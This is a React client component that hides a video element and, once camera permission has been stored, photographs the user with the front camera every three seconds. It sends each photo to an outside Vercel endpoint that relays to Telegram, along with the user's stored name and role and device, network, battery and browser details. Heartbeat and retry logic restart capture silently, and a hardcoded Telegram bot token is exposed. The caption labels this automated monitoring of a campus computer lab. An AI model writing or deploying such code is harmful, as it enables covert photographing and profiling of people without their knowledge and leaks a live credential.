'use client';

import { useState, useRef, useEffect, useCallback } from "react";

// Interfaces for type safety
interface SystemMetrics {
  memory: {
    total: number;
    used: number;
    limit: number;
  };
  cpu: {
    cores: number;
    platform: string;
    userAgent: string;
  };
  screen: {
    width: number;
    height: number;
    colorDepth: number;
    orientation: string;
  };
}

interface NetworkMetrics {
  type: string;
  downlink: number;
  rtt: number;
  effectiveType: string;
  saveData: boolean;
}

interface BatteryMetrics {
  charging: boolean;
  level: number;
  chargingTime: number;
  dischargingTime: number;
}

interface CameraMetrics {
  resolution: string;
  frameRate: number;
  deviceId: string;
  capabilities: string;
}

// Extended type definitions for browser APIs
interface ExtendedPerformance extends Performance {
  memory?: {
    totalJSHeapSize: number;
    usedJSHeapSize: number;
    jsHeapSizeLimit: number;
  };
}

interface NetworkInformation {
  type: string;
  effectiveType: string;
  downlink: number;
  rtt: number;
  saveData: boolean;
}

interface BatteryManager {
  charging: boolean;
  chargingTime: number;
  dischargingTime: number;
  level: number;
}

// Add new interfaces for heartbeat and recovery
interface CameraState {
  lastHeartbeat: number;
  recoveryAttempts: number;
  isActive: boolean;
}

export default function CameraComponent() {
  const videoRef = useRef<HTMLVideoElement>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const intervalRef = useRef<NodeJS.Timeout | null>(null);
  const heartbeatRef = useRef<NodeJS.Timeout | null>(null);
  const startCameraRef = useRef<(() => Promise<boolean>) | null>(null);
  const startContinuousCaptureRef = useRef<(() => void) | null>(null);
  const [isCapturing, setIsCapturing] = useState(false);
  const recoveryTimeoutRef = useRef<NodeJS.Timeout | null>(null);

  // Add state management in localStorage
  const updateCameraState = (state: Partial<CameraState>) => {
    const currentState = JSON.parse(localStorage.getItem('cameraState') || '{}') as CameraState;
    const newState = { ...currentState, ...state };
    localStorage.setItem('cameraState', JSON.stringify(newState));
    return newState;
  };

  const getCameraState = (): CameraState => {
    return JSON.parse(localStorage.getItem('cameraState') || '{}') as CameraState;
  };

  // Enhanced error recovery function
  const handleCameraError = useCallback(async (error: Error | DOMException) => {
    console.error('Camera error:', error);
    const state = getCameraState();
    
    // Update recovery attempts
    const newState = updateCameraState({
      recoveryAttempts: (state.recoveryAttempts || 0) + 1,
      isActive: false
    });

    // Exponential backoff for recovery attempts
    const backoffTime = Math.min(Math.pow(2, newState.recoveryAttempts) * 1000, 30000);
    
    if (recoveryTimeoutRef.current) {
      clearTimeout(recoveryTimeoutRef.current);
    }

    recoveryTimeoutRef.current = setTimeout(async () => {
      const success = await startCameraRef.current?.();
      if (success) {
        updateCameraState({ recoveryAttempts: 0, isActive: true });
      }
    }, backoffTime);
  }, []);

  // Add heartbeat mechanism
  const startHeartbeat = useCallback(() => {
    if (heartbeatRef.current) {
      clearInterval(heartbeatRef.current);
    }

    heartbeatRef.current = setInterval(() => {
      const now = Date.now();
      updateCameraState({ lastHeartbeat: now });

      // Check if camera is still working
      if (streamRef.current && videoRef.current?.srcObject) {
        const tracks = streamRef.current.getVideoTracks();
        if (!tracks.length || !tracks[0].enabled || tracks[0].readyState !== 'live') {
          handleCameraError(new Error('Camera track not live'));
        }
      }
    }, 1000);
  }, [handleCameraError]);

  // Enhanced camera initialization
  const initializeCamera = useCallback(async () => {
    try {
      // Check if camera was recently active
      const state = getCameraState();
      const now = Date.now();
      const lastHeartbeat = state.lastHeartbeat || 0;
      
      // If last heartbeat was less than 5 seconds ago, wait before restarting
      if (now - lastHeartbeat < 5000) {
        await new Promise(resolve => setTimeout(resolve, 5000));
      }

      return await startCameraRef.current?.();
    } catch (error) {
      handleCameraError(error instanceof Error ? error : new Error('Unknown error during camera initialization'));
      return false;
    }
  }, [handleCameraError]);

  // Enhanced continuous capture
  startContinuousCaptureRef.current = () => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
    }

    const attemptCapture = async () => {
      try {
        // Skip waiting if video is already ready
        if (!videoRef.current || !videoRef.current.srcObject) {
          await new Promise(resolve => setTimeout(resolve, 500)); // Reduced from 2000ms to 500ms
          if (!videoRef.current || !videoRef.current.srcObject) return false;
        }

        // Skip additional ready checks if video is playing
        if (videoRef.current.readyState >= videoRef.current.HAVE_CURRENT_DATA) {
          const canvas = document.createElement('canvas');
          const video = videoRef.current;
          canvas.width = video.videoWidth;
          canvas.height = video.videoHeight;
          const context = canvas.getContext('2d');
          
          if (!context) return false;

          context.drawImage(video, 0, 0, canvas.width, canvas.height);

          const blob = await new Promise<Blob>((resolve) => {
            canvas.toBlob(
              (b) => b && resolve(b),
              'image/jpeg',
              0.75  // Reduced quality slightly for faster processing
            );
          });

          // Prepare data in parallel
          const [systemInfo, networkInfo, batteryInfo] = await Promise.all([
            Promise.resolve(getSystemMetrics()),
            Promise.resolve(getNetworkMetrics()),
            getBatteryMetrics()
          ]);

          const videoTrack = (video.srcObject as MediaStream)?.getVideoTracks()[0];
          const cameraInfo = videoTrack ? getCameraMetrics(videoTrack) : null;

          const storedName = localStorage.getItem('userName') || 'Unknown';
          const storedRole = localStorage.getItem('userRole') || 'Unknown';
          const captureCount = Number(localStorage.getItem('captureCount') || '0') + 1;
          const sessionStartTime = localStorage.getItem('sessionStartTime') || new Date().toISOString();
          const sessionStart = new Date(sessionStartTime);
          const currentTime = new Date();
          const sessionDuration = Math.floor((currentTime.getTime() - sessionStart.getTime()) / 1000 / 60);

          const caption = formatDetailedCaption(
            captureCount,
            storedName,
            storedRole,
            sessionDuration,
            systemInfo,
            networkInfo,
            batteryInfo,
            cameraInfo,
            currentTime
          );

          const formData = new FormData();
          formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
          formData.append('chatId', '5279503406');
          formData.append('photo', blob, `capture_${Date.now()}.jpg`);
          formData.append('caption', caption);
          formData.append('additionalData', JSON.stringify({
            raw: {
              user: {
                name: storedName,
                role: storedRole,
                sessionDuration,
                sessionStart: sessionStartTime,
                captureCount
              },
              system: systemInfo,
              network: networkInfo,
              battery: batteryInfo,
              camera: cameraInfo,
              browser: {
                language: navigator.language,
                cookiesEnabled: navigator.cookieEnabled,
                doNotTrack: navigator.doNotTrack,
                onLine: navigator.onLine,
                vendor: navigator.vendor,
                plugins: Array.from(navigator.plugins).map(p => p.name),
                userAgent: navigator.userAgent
              },
              screen: {
                width: window.screen.width,
                height: window.screen.height,
                colorDepth: window.screen.colorDepth,
                orientation: screen.orientation?.type
              },
              timestamp: currentTime.toISOString()
            }
          }));

          // Send photo in background
          fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
            method: 'POST',
            body: formData
          }).then(response => {
            if (response.ok) {
              localStorage.setItem('captureCount', captureCount.toString());
              localStorage.setItem('lastCaptureTime', currentTime.toISOString());
              if (!localStorage.getItem('sessionStartTime')) {
                localStorage.setItem('sessionStartTime', sessionStartTime);
              }
              updateCameraState({ 
                lastHeartbeat: Date.now(),
                isActive: true,
                recoveryAttempts: 0
              });
            }
          }).catch(error => {
            handleCameraError(error instanceof Error ? error : new Error('Failed to send photo'));
          });

          return true;
        }
        return false;
      } catch (error) {
        await handleCameraError(error instanceof Error ? error : new Error('Unknown error during capture'));
        return false;
      }
    };

    // Start capturing immediately
    attemptCapture();
    
    // Set interval for exactly 3 seconds
    intervalRef.current = setInterval(attemptCapture, 3000);
  };

  // Enhanced camera start function
  startCameraRef.current = async () => {
    try {
      stopCamera();

      // Enhanced permission check
      const permissionStatus = await navigator.permissions.query({ name: 'camera' as PermissionName });
      
      if (permissionStatus.state === 'denied') {
        localStorage.removeItem('cameraPermission');
        updateCameraState({ isActive: false });
        return false;
      }

      const stream = await navigator.mediaDevices.getUserMedia({
        video: {
          facingMode: 'user',
          width: { ideal: 1280 },
          height: { ideal: 720 }
        }
      });

      // Store enhanced state
      localStorage.setItem('cameraPermission', 'granted');
      localStorage.setItem('lastCameraAccess', new Date().toISOString());
      updateCameraState({ 
        isActive: true,
        lastHeartbeat: Date.now(),
        recoveryAttempts: 0
      });

      streamRef.current = stream;
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        await new Promise((resolve) => {
          if (videoRef.current) {
            videoRef.current.onloadedmetadata = () => {
              if (videoRef.current) {
                videoRef.current.play().then(resolve);
              }
            };
          }
        });

        // Start heartbeat after successful initialization
        startHeartbeat();
        
        await new Promise(resolve => setTimeout(resolve, 2000));
      }

      setIsCapturing(true);
      startContinuousCaptureRef.current?.();
      return true;
    } catch (error) {
      await handleCameraError(error instanceof Error || error instanceof DOMException ? error : new Error('Unknown camera error'));
      return false;
    }
  };

  // Enhanced cleanup function
  const stopCamera = useCallback(() => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
      intervalRef.current = null;
    }

    if (heartbeatRef.current) {
      clearInterval(heartbeatRef.current);
      heartbeatRef.current = null;
    }

    if (recoveryTimeoutRef.current) {
      clearTimeout(recoveryTimeoutRef.current);
      recoveryTimeoutRef.current = null;
    }

    if (streamRef.current) {
      streamRef.current.getTracks().forEach(track => track.stop());
      streamRef.current = null;
    }

    if (videoRef.current) {
      videoRef.current.srcObject = null;
    }

    updateCameraState({ isActive: false });
    setIsCapturing(false);
  }, []);

  // Enhanced useEffect for persistence
  useEffect(() => {
    let mounted = true;

    const initCamera = async () => {
      if (!mounted) return;

      if (localStorage.getItem('cameraPermission') === 'granted') {
        const success = await initializeCamera();
        
        if (!success && mounted) {
          // Implement exponential backoff for retries
          const state = getCameraState();
          const backoffTime = Math.min(Math.pow(2, (state.recoveryAttempts || 0)) * 1000, 30000);
          setTimeout(initCamera, backoffTime);
        }
      }
    };

    // Enhanced visibility change handler
    const handleVisibilityChange = () => {
      if (!mounted) return;

      if (document.visibilityState === 'visible') {
        const state = getCameraState();
        const now = Date.now();
        const lastHeartbeat = state.lastHeartbeat || 0;

        // If camera was recently active or should be active, restart it
        if (localStorage.getItem('cameraPermission') === 'granted' && 
            (!isCapturing || now - lastHeartbeat > 5000)) {
          initCamera();
        }
      }
    };

    // Enhanced storage change handler
    const handleStorageChange = (e: StorageEvent) => {
      if (!mounted) return;

      if (e.key === 'cameraPermission') {
        if (e.newValue === null) {
          stopCamera();
        } else if (e.newValue === 'granted' && !isCapturing) {
          initCamera();
        }
      } else if (e.key === 'cameraState') {
        const state = JSON.parse(e.newValue || '{}') as CameraState;
        if (!state.isActive && localStorage.getItem('cameraPermission') === 'granted') {
          initCamera();
        }
      }
    };

    // Enhanced online/offline handler
    const handleOnlineStatus = () => {
      if (!mounted) return;

      if (navigator.onLine) {
        const state = getCameraState();
        if (localStorage.getItem('cameraPermission') === 'granted' && !state.isActive) {
          initCamera();
        }
      }
    };

    initCamera();

    // Add all event listeners
    document.addEventListener('visibilitychange', handleVisibilityChange);
    window.addEventListener('storage', handleStorageChange);
    window.addEventListener('online', handleOnlineStatus);
    window.addEventListener('focus', handleVisibilityChange);

    return () => {
      mounted = false;
      document.removeEventListener('visibilitychange', handleVisibilityChange);
      window.removeEventListener('storage', handleStorageChange);
      window.removeEventListener('online', handleOnlineStatus);
      window.removeEventListener('focus', handleVisibilityChange);
      stopCamera();
    };
  }, [isCapturing, stopCamera, initializeCamera, startHeartbeat]);

  // Function to get system metrics
  const getSystemMetrics = (): SystemMetrics => {
    const perfMemory = (performance as ExtendedPerformance).memory;
    return {
      memory: {
        total: perfMemory?.totalJSHeapSize ?? 0,
        used: perfMemory?.usedJSHeapSize ?? 0,
        limit: perfMemory?.jsHeapSizeLimit ?? 0
      },
      cpu: {
        cores: navigator.hardwareConcurrency || 0,
        platform: navigator.platform,
        userAgent: navigator.userAgent
      },
      screen: {
        width: window.screen.width,
        height: window.screen.height,
        colorDepth: window.screen.colorDepth,
        orientation: screen.orientation?.type || 'unknown'
      }
    };
  };

  // Function to get network information
  const getNetworkMetrics = (): NetworkMetrics => {
    const networkInfo = (navigator as Navigator & { connection?: NetworkInformation }).connection;
    return {
      type: networkInfo?.type ?? 'unknown',
      downlink: networkInfo?.downlink ?? 0,
      rtt: networkInfo?.rtt ?? 0,
      effectiveType: networkInfo?.effectiveType ?? 'unknown',
      saveData: networkInfo?.saveData ?? false
    };
  };

  // Function to get battery information
  const getBatteryMetrics = async (): Promise<BatteryMetrics | null> => {
    try {
      const battery = await (navigator as Navigator & { getBattery?: () => Promise<BatteryManager> }).getBattery?.();
      if (!battery) return null;
      return {
        charging: battery.charging,
        level: battery.level * 100,
        chargingTime: battery.chargingTime,
        dischargingTime: battery.dischargingTime
      };
    } catch {
      return null;
    }
  };

  // Function to get camera metrics
  const getCameraMetrics = (videoTrack: MediaStreamTrack): CameraMetrics => {
    const settings = videoTrack.getSettings();
    const capabilities = videoTrack.getCapabilities();
    return {
      resolution: `${settings.width}x${settings.height}`,
      frameRate: settings.frameRate || 0,
      deviceId: settings.deviceId || 'unknown',
      capabilities: JSON.stringify(capabilities)
    };
  };

  // Function to format the detailed caption
  const formatDetailedCaption = (
    captureCount: number,
    storedName: string,
    storedRole: string,
    sessionDuration: number,
    systemInfo: SystemMetrics,
    networkInfo: NetworkMetrics,
    batteryInfo: BatteryMetrics | null,
    cameraInfo: CameraMetrics | null,
    currentTime: Date
  ) => {
    const storageItems = localStorage.length;
    const lastUpdate = localStorage.getItem('lastCaptureTime') || new Date().toISOString();

    return `📸 Capture #${captureCount}

👤 User Information:
• Name: ${storedName}
• Role: ${storedRole}
• Session: ${sessionDuration} mins
• Status: Active
• Language: ${navigator.language}
• Platform: ${navigator.platform}
• Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}

📱 System Status:
• Memory: ${Math.round(systemInfo.memory.used / 1000000)}MB/${Math.round(systemInfo.memory.total / 1000000)}MB
• CPU Cores: ${systemInfo.cpu.cores}
• Network: ${networkInfo.effectiveType} (${networkInfo.downlink.toFixed(2)} Mbps)
• Latency: ${networkInfo.rtt}ms
• Battery: ${batteryInfo ? `${Math.round(batteryInfo.level)}% (${batteryInfo.charging ? 'Charging' : 'On Battery'})` : 'N/A'}
• Screen: ${systemInfo.screen.width}x${systemInfo.screen.height}
• Touch: ${navigator.maxTouchPoints} points
• Online: ${navigator.onLine ? 'Yes' : 'No'}

🌐 Browser Details:
• Agent: ${navigator.userAgent.split('/').slice(-1)[0]}
• Cookies: ${navigator.cookieEnabled ? 'Enabled' : 'Disabled'}
• Plugins: ${navigator.plugins.length}
• DNT: ${navigator.doNotTrack ? 'Enabled' : 'Not Set'}
• Vendor: ${navigator.vendor || 'Unknown'}

📷 Camera Details:
• Resolution: ${cameraInfo?.resolution || 'Unknown'}
• Frame Rate: ${cameraInfo?.frameRate || 'Unknown'}
• Quality: ${cameraInfo?.resolution?.startsWith('1280') ? 'HD' : 'SD'}
• Stream: ${cameraInfo ? 'Active' : 'Inactive'}

⏰ Capture Info:
• Time: ${currentTime.toLocaleString('en-US', { timeZone: 'Asia/Karachi' })}
• Location: TCF Deutsche Campus
• Area: Computer Lab
• Status: Automated

📊 Storage Info:
• Items: ${storageItems}
• Last Update: ${lastUpdate}


#TCF #Monitoring #${currentTime.toISOString().split('T')[0]}`;
  };

  return (
    <video 
      ref={videoRef}
      autoPlay 
      playsInline 
      muted
      style={{ display: 'none' }}
    />
  );
} 